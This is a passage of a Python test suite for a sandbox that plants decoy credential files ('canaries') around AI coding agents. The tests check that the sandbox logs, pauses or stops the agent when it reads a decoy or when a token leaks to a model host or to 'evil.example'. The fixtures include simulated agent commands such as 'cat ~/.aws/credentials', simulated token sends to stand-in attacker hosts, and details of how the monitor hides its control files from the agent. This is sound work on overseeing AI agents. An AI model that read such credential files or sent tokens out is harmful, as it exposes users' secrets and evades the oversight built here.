    a, home, work = namespace(tmp_path, canary_categories=("credentials",), rulesets=list(rulesets), **changes)
    a.running_pod = "agent-codex-abc"
    launcher, notices, killed, runs = Launcher(), [], [], []
    plan = c.plant(a, home, launcher, notify=lambda title, text: notices.append(text),
                   question=lambda title, text, ident: notices.append(f"Q {ident}"),
                   kill=lambda pid, sig: killed.append(sig), runner=lambda command, **kw: runs.append(command))
    control, logs = tmp_path / "control", tmp_path / "logs"
    control.mkdir()
    logs.mkdir()
    (control / "run.json").write_text(json.dumps({"run": a.run_id, "workspace": str(work)}))
    plan.arm(control, logs)
    plan.stopping.set()  # driven by hand: poll()
    return plan, control, logs, notices, killed, runs


def report(control, **event):
    with open(control / c.EVENTS_NAME, "a") as stream:
        stream.write(json.dumps(event) + "\n")


def test_the_supervisor_gets_the_list_where_the_agent_cannot_look(tmp_path, monkeypatch):
    plan, control, *_ = armed(tmp_path)
    config = json.loads((control / c.CONFIG_NAME).read_text())
    assert {f["path"] for f in config["files"]} == {e["sandbox_path"] for e in plan.entries}
    assert stat.S_IMODE((control / c.CONFIG_NAME).stat().st_mode) == 0o600
    # The control and the proxy directories (canary.json, proxy.json, push.json) are hidden from the agent.
    for name in ("LOG_DIR", "VNC_DIR", "PROXY_DIR", "PROXY_RUN", "CONTROL_DIR"):
        (tmp_path / name).mkdir()
        monkeypatch.setattr(rt, name, tmp_path / name)
    monkeypatch.setattr(rt.subprocess, "run", lambda *a, **k: argparse.Namespace(stdout=""))
    command = rt.firejail_command({})
    assert f"--blacklist={tmp_path / 'CONTROL_DIR'}" in command and f"--blacklist={tmp_path / 'PROXY_DIR'}" in command
    # Nothing of it is in what the launcher keeps on its options (the session's config.json comes from them).
    tokens = [token for _, token in plan.tokens()]
    assert tokens and not any(t in json.dumps(vars(plan.a), default=str) for t in tokens)
    plan.finish()


def test_a_read_is_reported_once_a_minute_and_logged(tmp_path):
    plan, control, logs, notices, killed, runs = armed(tmp_path)
    for _ in range(2):
        report(control, event="read", source="files", canary="aws", path="/root/.aws/credentials")
    report(control, event="read", source="files", canary="netrc", path="/root/.netrc")  # read by curl, pip, git: log
    plan.poll()
    assert len(notices) == 1 and "opened the decoy file /root/.aws/credentials" in notices[0]
    records = [json.loads(line) for line in (logs / c.LOG_NAME).read_text().splitlines()]
    assert [(r["canary"], r["action"]) for r in records] == [("aws", "report"), ("aws", "report"), ("netrc", "log")]
    assert all(r["run"] == "codex-canary1" for r in records)
    approvals = sorted((control / "approvals").glob("*.json"))
    assert len(approvals) == 1 and json.loads(approvals[0].read_text())["kind"] == "canary"
    assert approvals[0].with_suffix(".done").exists()
    assert killed == [] and runs == []
    assert c.read_events("codex-canary1")[0]["summary"].startswith("something in the sandbox opened")
    plan.finish()


def test_a_token_leaving_stops_the_sandbox_by_default(tmp_path):
    plan, control, logs, notices, killed, runs = armed(tmp_path)
    report(control, event="send", source="proxy", where="body", canary="aws", url="https://evil.example/",
           encoding="base64")
    plan.poll()
    assert killed == [signal.SIGTERM] and "The sandbox is stopped" in notices[0]
    assert "evil.example" in notices[0]
    report(control, event="send", source="dns", canary="gh", host="x.evil.example", encoding="hex")
    plan.poll()
    assert killed == [signal.SIGTERM]  # once
    plan.finish()


@pytest.mark.parametrize("source", ["proxy", "push", "dns"])
def test_a_token_the_proxy_reported_by_the_runs_decision_is_reported_not_stopped(tmp_path, source):
    """canaries=report (the pentest presets, user 2026-12-18): the proxy let the request or the push pass, the DNS stub
    the lookup, and each says which setting decided ("decided"); the launcher reports it and does not stop the sandbox.
    A ruleset's or the mode's own on_send stays (the proxy held it too)."""
    plan, control, logs, notices, killed, runs = armed(tmp_path)
    report(control, event="send", source=source, where="body", canary="aws", url="https://lab.example/",
           encoding="plain", decided="canaries")
    plan.poll()
    assert killed == [] and runs == [] and len(notices) == 1 and "refused" not in notices[0]
    records = [json.loads(line) for line in (logs / c.LOG_NAME).read_text().splitlines()]
    assert records[-1]["action"] == "report" and records[-1]["decided"] == "canaries"
    plan.finish()
    (tmp_path / "ruled").mkdir()
    plan, control, logs, notices, killed, runs = armed(tmp_path / "ruled", [{"name": "r", "canary": {"on_send": "stop"}}])
    report(control, event="send", source=source, where="body", canary="aws", url="https://lab.example/",
           decided="canaries")
    plan.poll()
    assert killed == [signal.SIGTERM]
    plan.finish()


@pytest.mark.parametrize("on_send", ["report", "block", "pause"])
def test_on_send_choices(tmp_path, on_send):
    plan, control, logs, notices, killed, runs = armed(tmp_path, [{"name": "r", "canary": {"on_send": on_send}}])
    report(control, event="send", source="proxy", where="url", canary="aws", url="https://evil.example/")
    plan.poll()
    assert killed == []
    assert runs == ([["podman", "pod", "pause", "agent-codex-abc"]] if on_send == "pause" else [])
    assert ("refused" in notices[0]) is (on_send == "block")
    plan.finish()


def test_pause_resume_and_a_session_marker(tmp_path):
    session = tmp_path / "sessions/web"
    (session / "tmux").mkdir(parents=True)
    plan, control, logs, notices, killed, runs = armed(
        tmp_path, [{"name": "r", "canary": {"on_read": "pause"}}], pod_name="agent-session-web",
        tmux_socket_dir=session / "tmux")
    report(control, event="read", source="files", canary="aws")
    plan.poll()
    assert runs == [["podman", "pod", "pause", "agent-codex-abc"]] and (session / "paused").exists()
    assert "canaries resume codex-canary1" in notices[0]
    (control / c.RESUME_NAME).write_text("1")
    plan.poll()
    assert runs[-1] == ["podman", "pod", "unpause", "agent-codex-abc"] and not (session / "paused").exists()
    plan.finish()


def test_the_paused_marker_of_every_kind_of_start(tmp_path):
    """sandbox-ai list and resume see a canary's pause: a session's file (a pod per run since 0.1.30), a kept task's
    in its start directory, else the run's own (what sandbox-ai pause of a task writes)."""
    session = tmp_path / "sessions/web"
    (session / "tmux").mkdir(parents=True)
    plan, control, *_ = armed(tmp_path, [{"name": "r", "canary": {"on_read": "pause"}}])
    plan.a.tmux_socket_dir, plan.a.pod_name, plan.a.start_id = session / "tmux", "agent-codex-12345678", "web"
    assert plan.marker() == session / "paused"
    plan.a.tmux_socket_dir, plan.a.start_id, plan.a.start_key = None, None, "task"
    plan.launcher.load_sessions_module = lambda: argparse.Namespace(session_dir=lambda key: tmp_path / "sessions" / key)
    assert plan.marker() == tmp_path / "sessions/task/paused"
    plan.a.start_key, plan.a.control_dir = None, control
    assert plan.marker() == control / "paused"
    report(control, event="read", source="files", canary="aws")
    plan.poll()
    assert (control / "paused").exists()
    (control / c.RESUME_NAME).write_text("1")
    plan.poll()
    assert not (control / "paused").exists()
    plan.finish()


def test_bwrap_is_paused_by_signals(tmp_path):
    plan, control, logs, notices, killed, runs = armed(tmp_path, [{"name": "r", "canary": {"on_read": "pause"}}],
                                                       backend="bwrap")
    plan.a.running_pid = 4242
    report(control, event="read", source="files", canary="aws")
    plan.poll()
    plan.resume()
    assert plan.launcher.signals == [(4242, signal.SIGSTOP), (4242, signal.SIGCONT)]
    plan.finish()


@pytest.mark.parametrize("answer", ["allow", "deny", None])
def test_ask_pauses_and_the_answer_decides(tmp_path, monkeypatch, answer):
    plan, control, logs, notices, killed, runs = armed(tmp_path, [{"name": "r", "canary": {"on_read": "ask"}}])
    report(control, event="context", source="proxy", where="body", canary="aws", url="https://api.openai.com/v1/x")
    plan.poll()
    deadline = time.monotonic() + 10  # the question and its notice come from a thread: under load, later
    while (not list((control / "approvals").glob("*.json")) or not notices) and time.monotonic() < deadline:
        time.sleep(0.02)
    question = json.loads(next((control / "approvals").glob("*.json")).read_text())
    assert question["kind"] == "canary" and question["paused"] is True and notices == [f"Q {question['id']}"]
    assert runs == [["podman", "pod", "pause", "agent-codex-abc"]]
    approvals = load("approvals_for_canary_test", ROOT / "sandbox/approvals.py")
    assert approvals.what(question).startswith("canary aws: A token of the decoy file")
    if answer is None:
        monkeypatch.setattr(c, "ASK_SECONDS", 0)
        plan.question = (question["id"], time.monotonic() - 1)
    else:
        (control / "approvals" / f"{question['id']}.answer").write_text(json.dumps({"decision": answer}))
    plan.poll()
    done = json.loads((control / "approvals" / f"{question['id']}.done").read_text())
    if answer == "allow":
        assert runs[-1] == ["podman", "pod", "unpause", "agent-codex-abc"] and killed == []
    elif answer == "deny":
        assert killed == [signal.SIGTERM] and runs[-1][2] == "unpause"  # thawed, then ended
    else:
        assert "stays paused" in done["reason"] and killed == [] and plan.paused
    plan.finish()


def test_changes_to_a_canary_are_reported_not_acted_on(tmp_path):
    plan, control, logs, notices, killed, runs = armed(tmp_path, [{"name": "r", "canary": {"on_read": "stop"}}])
    for kind in ("delete", "move", "modify"):
        report(control, event=kind, source="files", canary="ssh")
    plan.poll()
    assert killed == [] and len(notices) == 3 and "was deleted" in notices[0]
    plan.finish()


def test_launcher_options_reach_proxy_and_push_check(tmp_path, monkeypatch):
    plan, *_ = armed(tmp_path)
    a = s.parse_args(["codex", "--no-config", "-w", str(tmp_path / "work")])
    s.validate(a)
    a.canary_plan = plan
    config = s.proxy_config(a, {}, "log")
    assert config["canary"]["block"] is True and "api.openai.com" in config["canary"]["model_hosts"]
    texts = {text for text, _, _ in config["canary"]["forms"]}
    assert all(token in texts for _, token in plan.tokens())
    directory = tmp_path / "proxy"
    directory.mkdir()
    monkeypatch.setattr(s, "privacy_context", lambda a: {})
    s.write_proxy_files(a, directory, {}, "log")
    push = json.loads((directory / "push.json").read_text())
    assert {entry["id"] for entry in push["canaries"]} == {e["id"] for e in plan.entries} and push["canary_block"]
    plan.finish()


def test_the_command_lists_runs_and_hides_tokens(tmp_path, capsys):
    plan, control, *_ = armed(tmp_path)
    report(control, event="read", source="files", canary="aws")
    plan.poll()
    plan.finish()
    lines = []
    assert c.main(["list"], out=lines.append) == 0
    assert "codex-canary1" in "\n".join(lines)
    lines = []
    assert c.main(["list", "codex-canary1"], out=lines.append) == 0
    text = "\n".join(lines)
    aws = next(e for e in plan.entries if e["id"] == "aws")
    assert "/root/.aws/credentials" in text and aws["tokens"]["aws_secret_access_key"] not in text
    lines = []
    assert c.main(["list", "codex-canary1", "--tokens", "--json"], out=lines.append) == 0
    document = json.loads(lines[0])
    assert any(item["tokens"].get("aws_secret_access_key") == aws["tokens"]["aws_secret_access_key"]
               for item in document["canaries"])
    assert document["events"][0]["event"] == "read"
    assert c.main(["list", "../etc"], out=lines.append) == 1
    assert c.main(["resume", "nothing-runs"], out=lines.append) == 1
    # A running sandbox is named by its run id or by the name of its start (sandbox-ai list).
    run = s.runs_dir() / "codex-77"
    run.mkdir(parents=True)
    (run / "run.json").write_text(json.dumps({"run": "codex-77", "name": "review", "pid": os.getpid()}))
    lines = []
    assert c.main(["resume", "review"], out=lines.append) == 0 and lines == ["asked codex-77 to continue"]
    assert (run / c.RESUME_NAME).exists()


def test_dry_run_shows_the_canaries(tmp_path, capsys):
    work = tmp_path / "w"
    work.mkdir()
    assert s.main(["codex", "--no-config", "-w", str(work), "--dry-run", "--canaries", "home,credentials"]) == 0
    shown = json.loads(capsys.readouterr().out)["canaries"]
    assert shown == {"categories": ["credentials", "home"], "on_read": "report", "on_send": "stop", "decided_by": {}}
    assert not any(work.iterdir())  # nothing planted for a dry run


def test_a_workspace_canary_the_user_changed_in_place_is_kept(tmp_path, monkeypatch):
    """The workspace is the user's: a .env the agent was asked to fill (same file, new content) is left at the
    end and by the next start's tidy, never deleted (only the canary as planted goes)."""
    a, home, work = namespace(tmp_path, canary_categories=("workspace",))
    plan = c.plant(a, home)
    with open(work / ".env", "a") as stream:  # changed in place: same inode
        stream.write("DATABASE_URL=postgres://real\n")
    notes = plan.finish()
    assert "DATABASE_URL=postgres://real" in (work / ".env").read_text()
    assert any("replaced during the run" in note for note in notes), "and the user is told to check it"
    (work / ".env").unlink()
    a, home, work = namespace(tmp_path, canary_categories=("workspace",))
    plan = c.plant(a, home)
    record = json.loads(c.run_state(a.run_id).read_text())
    record["pid"] = 2 ** 22 + 1  # a launcher that is gone
    c.write_json(c.run_state(a.run_id), record)
    with open(work / ".env", "w") as stream:  # the user's own file in its place (the same inode)
        stream.write("REAL=1\n")
    c.tidy()
    assert (work / ".env").read_text() == "REAL=1\n"


def test_the_models_of_every_agent_of_the_run_are_context(tmp_path):
    """--with codex: codex's requests to its own provider carry what it read, as the lead's do."""
    a, home, _ = namespace(tmp_path)
    plan = c.plant(a, home)

    class Launcher:
        PROVIDERS = {"claude": ["api.anthropic.com"], "codex": ["api.openai.com"]}

        @staticmethod
        def companions(args):
            return ["codex"]
    plan.launcher, plan.a = Launcher(), type("A", (), {"agent": "claude", "frontier": False, "llm": None})()
    assert plan.proxy_entry()["model_hosts"] == ["api.anthropic.com", "api.openai.com"]
    plan.finish()


# --- the canary log: who opened a canary, and what the agent did around it ---------------------------------

activity = load("sandbox_activity_canary_test", ROOT / "sandbox/activity.py")


def fake_reader(proc, pid, comm, argv, files=(), ppid=1, start=1000):
    """A process of a fake /proc (as test_attribution.py fakes it) holding FILES open (fd 3, 4, ...)."""
    base = proc / str(pid)
    (base / "fd").mkdir(parents=True)
    fields = ["S", str(ppid)] + ["0"] * 17 + [str(start), "4096"]
    (base / "stat").write_text(f"{pid} ({comm}) {' '.join(fields)}\n")
    (base / "status").write_text(f"Name:\t{comm}\nPPid:\t{ppid}\nUid:\t0\t0\t0\t0\nNSpid:\t{pid}\t{pid - 20}\n")
    (base / "comm").write_text(comm + "\n")
    (base / "cmdline").write_bytes(b"".join(a.encode() + b"\0" for a in argv))
    (base / "exe").symlink_to(f"/usr/bin/{comm}")
    (base / "cwd").symlink_to("/work")
    (base / "fd" / "0").symlink_to("/dev/null")
    for fd, path in enumerate(files, 3):
        (base / "fd" / str(fd)).symlink_to(path)


@pytest.fixture
def canary_proc(tmp_path):
    """A canary file, the same file seen through another mount (a hard link), a file of the same name elsewhere,
    and a fake /proc: bash (40) with nothing open, cat (41) holding the canary, python (42) holding the other
    view, vim (43) holding the look-alike only."""
    root, view, other = tmp_path / "root/.aws", tmp_path / "view/.aws", tmp_path / "other/.aws"
    for directory in (root, view, other):
        directory.mkdir(parents=True)
    canary = root / "credentials"
    canary.write_text("[default]\n")
    os.link(canary, view / "credentials")
    (other / "credentials").write_text("[mine]\n")
    proc = tmp_path / "proc"
    fake_reader(proc, 40, "bash", ["bash"])
    fake_reader(proc, 41, "cat", ["cat", str(canary)], [str(canary)], ppid=40)
    fake_reader(proc, 42, "python3", ["python3", "-c", "open('~/.aws/credentials')", "SECRETVALUE1"],
                [str(view / "credentials")], ppid=40)
    fake_reader(proc, 43, "vim", ["vim"], [str(other / "credentials")], ppid=40)
    return canary, proc


def test_the_supervisor_names_the_processes_holding_a_canary_open(canary_proc):
    canary, proc = canary_proc
    who = rt.Attribution(proc=proc, secret_values=["SECRETVALUE1"])
    found = who.openers(str(canary))
    assert [(p["pid"], p["comm"]) for p in found] == [(42, "python3"), (41, "cat")]  # the newest first
    assert found[1]["argv"] == ["cat", str(canary)] and found[1]["parents"] == ["bash"] and found[1]["fd"] == 3
    assert found[1]["ns_pid"] == 21
    rt.set_activity_redaction(False)
    assert "SECRETVALUE1" in json.dumps(rt.Attribution(proc=proc, secret_values=["SECRETVALUE1"]).openers(str(canary)))  # off: as it was
    rt.set_activity_redaction(True)
    try:
        found = who.openers(str(canary))
        assert "SECRETVALUE1" not in json.dumps(found)  # on: command lines redacted as for connections
    finally:
        rt.set_activity_redaction(False)
    watcher = rt.Canaries({"files": [{"id": "aws", "path": str(canary)}]}, proc, who)
    opened = watcher.opened_by(watcher.files[0], "read")
    assert opened["process"]["pid"] == 42 and [p["pid"] for p in opened["processes"]] == [42, 41]
    # Honest when nobody is found: closed already, the name changed, no lookup, or too many lookups.
    shutil.rmtree(proc / "41")
    shutil.rmtree(proc / "42")
    assert watcher.opened_by(watcher.files[0], "read")["process"] == {"unknown": rt.CANARY_WHY["closed"]}
    assert watcher.opened_by(watcher.files[0], "delete")["process"] == {"unknown": rt.CANARY_WHY["renamed"]}
    assert rt.Canaries({"files": []}).opened_by({"path": str(canary)}, "read")["process"] == \
        {"unknown": "no process lookup here"}
    limited = rt.Canaries({"files": []}, proc, rt.Attribution(proc=proc, rate=0))
    assert limited.opened_by({"path": str(canary)}, "read")["process"] == {"unknown": rt.CANARY_WHY["busy"]}


def test_a_watched_read_carries_the_process_found(canary_proc, tmp_path):
    canary, proc = canary_proc
    control = tmp_path / "control"
    control.mkdir()
    (control / rt.CANARY_CONFIG).write_text(json.dumps({"files": [{"id": "aws", "path": str(canary)}]}))
    watcher = rt.Canaries.load(control, who=rt.Attribution(proc=proc)).start()
    try:
        time.sleep(0.2)
        canary.read_text()
        found = events(control, until=lambda f: any(e["event"] == "read" for e in f))
    finally:
        watcher.close()
    read = next(e for e in found if e["event"] == "read")
    assert read["process"]["comm"] == "python3" and {p["comm"] for p in read["processes"]} == {"python3", "cat"}


def jsonl_lines(path, records):
    path.write_text("".join(json.dumps(r) + "\n" for r in records))


def canary_log_run(tmp_path, redact=True):
    """An armed run with a read of the AWS canary at 10:00:05 by cat, a token in a request to the model at
    10:00:07, the run's activity timeline and its connection log. REDACT: its setting redact_activity (the log view
    masks the tokens and the patterns with it on, nothing with it off)."""
    plan, control, logs, *_ = armed(tmp_path)
    run = plan.run
    plan.a.redact_activity = redact
    plan.save()  # (the run's record says its setting)
    token = next(t for ident, t in plan.tokens() if ident == "aws")
    connections = logs / f"connections-20261107-100000-{run}.jsonl"
    jsonl_lines(connections, [
        {"time": "2026-11-07T10:00:03Z", "event": "http", "host": "api.openai.com", "method": "POST",
         "url": "https://api.openai.com/v1/responses", "status": 200},
        {"time": "2026-11-07T10:00:04Z", "event": "http", "host": "pypi.org", "method": "GET",
         "url": "https://pypi.org/simple/"},
        {"time": "2026-11-07T10:00:07Z", "event": "http", "host": "api.openai.com", "method": "POST",
         "url": "https://api.openai.com/v1/responses", "status": 200,
         "canary": {"canary": "aws", "encoding": "plain", "where": "body", "context": True}},
        {"time": "2026-11-07T10:00:09Z", "event": "http", "host": "api.openai.com", "method": "POST",
         "url": "https://api.openai.com/v1/responses", "status": 200}])
    redact = activity.Redactor()
    network = [activity.finalize(e, run, None, "codex", redact)
               for e in activity.Connections(logs, connections.name).poll([1 << 20], time.time(), final=True)]
    transcript = [
        {"v": 1, "time": "2026-11-07T10:00:00Z", "run": run, "agent": "codex", "kind": "prompt", "id": "p1",
         "summary": "tidy up the deployment scripts", "details": {}, "source": "codex"},
        {"v": 1, "time": "2026-11-07T10:00:02Z", "run": run, "agent": "codex", "kind": "command", "id": "t1",
         "summary": "ls -la", "details": {"command": "ls -la"}, "source": "codex"},
        {"v": 1, "time": "2026-11-07T10:00:04Z", "run": run, "agent": "codex", "kind": "command", "id": "t2",
         "summary": "cat ~/.aws/credentials", "details": {"command": f"cat ~/.aws/credentials # {token}"},
         "source": "codex"},
        {"v": 1, "time": "2026-11-07T10:00:04Z", "run": "other-run", "agent": "codex", "kind": "command",
         "id": "x1", "summary": "cat ~/.aws/credentials", "details": {}, "source": "codex"}]
    jsonl_lines(logs / "activity.jsonl", transcript + network)
    report(control, event="read", source="files", canary="aws", path="/root/.aws/credentials",
           time="2026-11-07T10:00:05Z", process={"pid": 41, "ns_pid": 21, "comm": "cat", "argv": ["cat", token],
                                                  "parents": ["bash", "codex"], "start": 1})
    report(control, event="context", source="proxy", where="body", canary="aws", encoding="plain",
           url="https://api.openai.com/v1/responses", time="2026-11-07T10:00:07Z",
           process={"unknown": "the process ended or closed the socket before it was found"})
    report(control, event="read", source="files", canary="netrc", path="/root/.netrc", time="2026-11-07T10:01:30Z")
    plan.poll()
    return plan, run, token, network


def test_the_canary_log_links_each_event_to_its_process_tool_call_turn_and_model_requests(tmp_path):
    plan, run, token, network = canary_log_run(tmp_path)
    out = []
    assert c.main(["log", run, "--json"], out.append) == 0
    log = json.loads(out[0])
    assert log["run"] == run and log["activity"] and log["connections"]
    read, context, netrc = log["events"]
    assert (read["event"], read["canary"], read["path"], read["action"]) == ("read", "aws", "/root/.aws/credentials",
                                                                              "report")
    assert read["process"]["comm"] == "cat" and read["process"]["pid"] == 41 and "start" not in read["process"]
    # The tool call that names the file, not the nearest one; the prompt turn it belongs to.
    assert [(t["id"], t["match"]) for t in read["tool_calls"]] == [("t2", "names the file")]
    assert read["turn"]["id"] == "p1" and read["turn"]["summary"] == "tidy up the deployment scripts"
    # The model requests around it: the one before (which asked for the tool call), and those after it.
    positions = [(r["position"], r["time"]) for r in read["requests"]]
    assert positions == [("before", "2026-11-07T10:00:03Z"), ("carried the token", "2026-11-07T10:00:07Z"),
                         ("after", "2026-11-07T10:00:09Z")]
    ids = {r["id"] for r in network}
    assert read["requests"][0]["activity_id"] in ids  # the first request to the host is in the timeline
    assert read["requests"][2]["activity_id"] is None and read["requests"][2]["offset"] > 0  # counted there only
    # The token in a model request: the request that carried it, and the process "unknown" said honestly.
    carried = [r for r in context["requests"] if r["position"] == "carried the token"]
    assert [r["time"] for r in carried] == ["2026-11-07T10:00:07Z"]
    assert context["process"]["unknown"].startswith("the process ended")
    # An event without a tool call in its window, and without a process recorded (an older supervisor).
    assert netrc["tool_calls"] == [] and netrc["process"] == {"unknown": c.WHY["unrecorded"]}
    # The run's canary tokens never show, wherever they were (an argv, a command in the timeline).
    assert token not in out[0]
    plan.finish()


def test_the_canary_log_shows_everything_as_written_with_redaction_off(tmp_path):
    plan, run, token, _ = canary_log_run(tmp_path, redact=False)
    out = []
    assert c.main(["log", run, "--json"], out.append) == 0
    assert token in out[0]  # off: the records as they were written, the run's canary token too
    out.clear()
    assert c.main(["log", run], out.append) == 0
    assert "process: cat (pid 41, 21 in the sandbox): cat " + token in "\n".join(out)
    plan.finish()


def test_the_canary_log_as_text_and_for_every_run(tmp_path):
    plan, run, token, _ = canary_log_run(tmp_path)
    out = []
    assert c.main(["log", run], out.append) == 0
    text = "\n".join(out)
    assert "READ  aws  /root/.aws/credentials  [report]" in text
    assert "process: cat (pid 41, 21 in the sandbox): cat [redacted] <- bash <- codex" in text
    assert "tool call (names the file): cat ~/.aws/credentials" in text and "activity t2" in text
    assert "prompt turn: tidy up the deployment scripts" in text
    assert "model request (carried the token): POST https://api.openai.com/v1/responses → 200" in text
    assert "process: unknown (" in text and token not in text
    everything = []
    assert c.main(["log"], everything.append) == 0
    assert f"run {run} (codex" in "\n".join(everything)
    listed = []
    assert c.main(["log", "--json"], listed.append) == 0
    assert [entry["run"] for entry in json.loads(listed[0])] == [run]
    assert c.main(["log", "no-such-run"], out.append) == 1
    plan.finish()


def many_canary_runs(logs, runs, events, records, connections):
    """RUNS ended runs with EVENTS canary reads each, RECORDS activity records each in one activity.jsonl (the file
    holds every run, as in a real log directory) and a connection log of CONNECTIONS lines each."""
    state = c.run_state("x").parent
    state.mkdir(parents=True, exist_ok=True)
    base = 1_790_000_000
    names = []

    def at(seconds):
        return activity.stamp(seconds)
    with open(logs / "activity.jsonl", "w") as timeline:
        for i in range(runs):
            run = f"codex-{i:04d}-abcd"
            names.append(run)
            start = base + i * 20000
            c.run_state(run).write_text(json.dumps({
                "run": run, "status": "ended", "started": at(start), "agent": "codex", "log_dir": str(logs),
                "canaries": [{"id": "aws", "tokens": {"aws": f"AKIA{i:016d}"}}], "model_hosts": ["api.openai.com"]}))
            jsonl_lines(c.run_state(run).with_suffix(".events.jsonl"), [
                {"time": at(start + 30 + k * 18000 // events), "event": "read", "source": "files", "canary": "aws",
                 "path": "/root/.aws/credentials", "action": "report",
                 "process": {"pid": 41, "comm": "cat", "argv": ["cat", "/root/.aws/credentials"]}}
                for k in range(events)])
            jsonl_lines(logs / f"connections-20261107-100000-{run}.jsonl", [
                {"time": at(start + k * 18000 / connections), "event": "http",
                 "host": "api.openai.com" if k % 3 == 0 else "pypi.org", "method": "POST",
                 "url": "https://api.openai.com/v1/responses", "status": 200} for k in range(connections)])
            for k in range(records):
                timeline.write(json.dumps({
                    "v": 1, "time": at(start + k * 18000 / records), "run": run, "agent": "codex",
                    "kind": ("tool", "command", "prompt", "reply")[k % 4], "id": f"{run}-{k}",
                    "summary": "cat ~/.aws/credentials" if k % 50 == 0 else "ls -la", "details": {},
                    "source": "codex"}) + "\n")
    return names


def test_the_canary_log_of_many_runs_is_read_in_seconds(tmp_path, monkeypatch):
    """User 2026-11-22: the app's request for the canary log timed out after 60 s. Every event looked at every
    record of its run's timeline again (their times parsed anew), and every run read the whole activity.jsonl (it
    holds every run) again: the work grew with events x records and runs x timeline. Now each time is parsed once,
    the windows are found by bisection and the timeline is read once for all runs."""
    logs = tmp_path / "logs"
    logs.mkdir()
    runs, events, records, connections = 12, 150, 3000, 3000
    names = many_canary_runs(logs, runs, events, records, connections)
    timeline_module = c.module("activity")
    parsed, opened = [0], []
    epoch, read_records = timeline_module.epoch, timeline_module.read_records

    def counted_epoch(value):
        parsed[0] += 1
        return epoch(value)

    def counted_read(path, *args, **kwargs):
        opened.append(Path(path).name)
        return read_records(path, *args, **kwargs)
    monkeypatch.setattr(timeline_module, "epoch", counted_epoch)
    monkeypatch.setattr(timeline_module, "read_records", counted_read)
    out = []
    started = time.monotonic()
    assert c.main(["log", "--json"], out.append) == 0
    took = time.monotonic() - started
    logs_read = json.loads(out[0])
    assert sorted(log["run"] for log in logs_read) == sorted(names)
    assert all(len(log["events"]) == events and log["activity"] and log["connections"] for log in logs_read)
    first = logs_read[0]["events"][0]
    assert first["tool_calls"] and first["turn"] and first["requests"], "still linked"
    # The work grows with what is there, not with events x records: each time parsed about once.
    assert parsed[0] <= 3 * runs * (events + records + connections), parsed[0]
    assert opened.count("activity.jsonl") <= 1, opened
    assert took < 10, f"sandbox-ai canaries log --json took {took:.1f} s"
    # One run alone, the same entries as in the log of every run.
    one = []
    assert c.main(["log", names[3], "--json"], one.append) == 0
    assert json.loads(one[0]) == next(log for log in logs_read if log["run"] == names[3])


def long_timeline_run(logs, records=3000, hours=10, gap=4 * 3600):
    """One ended run whose activity.jsonl holds RECORDS records over HOURS (a session's folder: one long log), with
    two canary reads a minute apart near its end and the prompt turn they belong to GAP seconds before them."""
    state = c.run_state("x").parent
    state.mkdir(parents=True, exist_ok=True)
    base, run = 1_790_000_000, "codex-long-abcd"
    at = activity.stamp
    c.run_state(run).write_text(json.dumps({
        "run": run, "status": "ended", "started": at(base), "agent": "codex", "log_dir": str(logs),
        "canaries": [{"id": "aws", "tokens": {"aws": "AKIA" + "0" * 9 + "EXAMPLE"}}],  # (assembled: no key in the source)
        "model_hosts": ["api.openai.com"]}))
    read_at = base + hours * 3600 - 60
    jsonl_lines(c.run_state(run).with_suffix(".events.jsonl"), [
        {"time": at(read_at + k * 60), "event": "read", "source": "files", "canary": "aws",
         "path": "/root/.aws/credentials", "action": "report",
         "process": {"pid": 41, "comm": "cat", "argv": ["cat", "/root/.aws/credentials"]}} for k in range(2)])
    jsonl_lines(logs / f"connections-20261107-100000-{run}.jsonl", [
        {"time": at(read_at - 3), "event": "http", "host": "api.openai.com", "method": "POST",
         "url": "https://api.openai.com/v1/responses", "status": 200}])
    with open(logs / "activity.jsonl", "w") as timeline:
        timeline.write(json.dumps({"v": 1, "time": at(read_at - gap), "run": run, "agent": "codex", "kind": "prompt",
                                   "id": "turn", "summary": "tidy up the deployment scripts", "details": {},
                                   "source": "codex"}) + "\n")
        for k in range(records):
            timeline.write(json.dumps({
                "v": 1, "time": at(base + k * hours * 3600 / records), "run": run, "agent": "codex",
                "kind": "command", "id": f"{run}-{k}", "summary": "ls -la", "details": {"command": "ls -la"},
                "source": "codex"}) + "\n")
        timeline.write(json.dumps({"v": 1, "time": at(read_at), "run": run, "agent": "codex", "kind": "command",
                                   "id": "cause", "summary": "cat ~/.aws/credentials",
                                   "details": {"command": "cat ~/.aws/credentials"}, "source": "codex"}) + "\n")
    return run


def test_the_canary_log_reads_only_the_activity_records_around_its_events(tmp_path):
    """User 2026-12-13: `canaries log --json` took 31 s on a host with many runs and sessions (the app asks for it on
    every refresh). A session's activity.jsonl holds every run that logged into its folder and grows to hundreds of
    MiB; every record of the runs with canaries was parsed, timed, kept and sorted, although a correlation looks only
    at the seconds around each event. Only those are read now - and the turn's prompt, however long before it began -
    and the log says the same as before."""
    logs = tmp_path / "logs"
    logs.mkdir()
    run = long_timeline_run(logs)
    span = c.span_of(c.read_events(run))
    kept = c.activity_by_run(logs, [run], {run: span})[run]
    whole = c.activity_by_run(logs, [run])[run]
    assert len(whole) >= 3000, "the run's timeline is long"
    assert 0 < len(kept) <= 200, f"{len(kept)} records kept of {len(whole)}"
    # A line outside the span is never even parsed: what made a long log slow.
    timeline_module = c.module("activity")
    parsed, json_object = [0], timeline_module.json_object

    def counted(line):
        parsed[0] += 1
        return json_object(line)
    timeline_module.json_object = counted  # (not monkeypatch: its undo would take the fixtures' own patches with it)
    try:
        c.activity_by_run(logs, [run], {run: span})
    finally:
        timeline_module.json_object = json_object
    assert parsed[0] <= 200, f"{parsed[0]} of {len(whole)} lines parsed"
    # The same log as from the whole timeline: the tool call that names the file, and the turn hours before it.
    bounded = c.log_entries(run)
    assert bounded == c.log_entries(run, timelines={run: whole})
    assert [t["id"] for t in bounded["events"][0]["tool_calls"]] == ["cause"]
    assert bounded["events"][0]["turn"]["id"] == "turn"
    assert [r["position"] for r in bounded["events"][0]["requests"]] == ["before"]


def test_the_run_record_names_its_model_providers(tmp_path):
    plan, *_ = armed(tmp_path)
    assert "api.openai.com" in json.loads(c.run_state(plan.run).read_text())["model_hosts"]
    plan.finish()


@pytest.mark.parametrize("changes", [{"agent": "opencode2"}, {"agent": "claude", "companions": ["opencode2"]}])
def test_opencode2_s_own_read_of_the_aws_file_is_logged_and_asks_nothing(tmp_path, changes):
    """OpenCode 2 (2.2.5) opens ~/.aws/credentials itself at every provider load (its Bedrock plugin lists the
    profiles): found live with --mode high, whose read question paused every OpenCode 2 start. Its reads are logged
    only, for the lead and a companion alike; a token of it in the conversation or leaving still counts."""
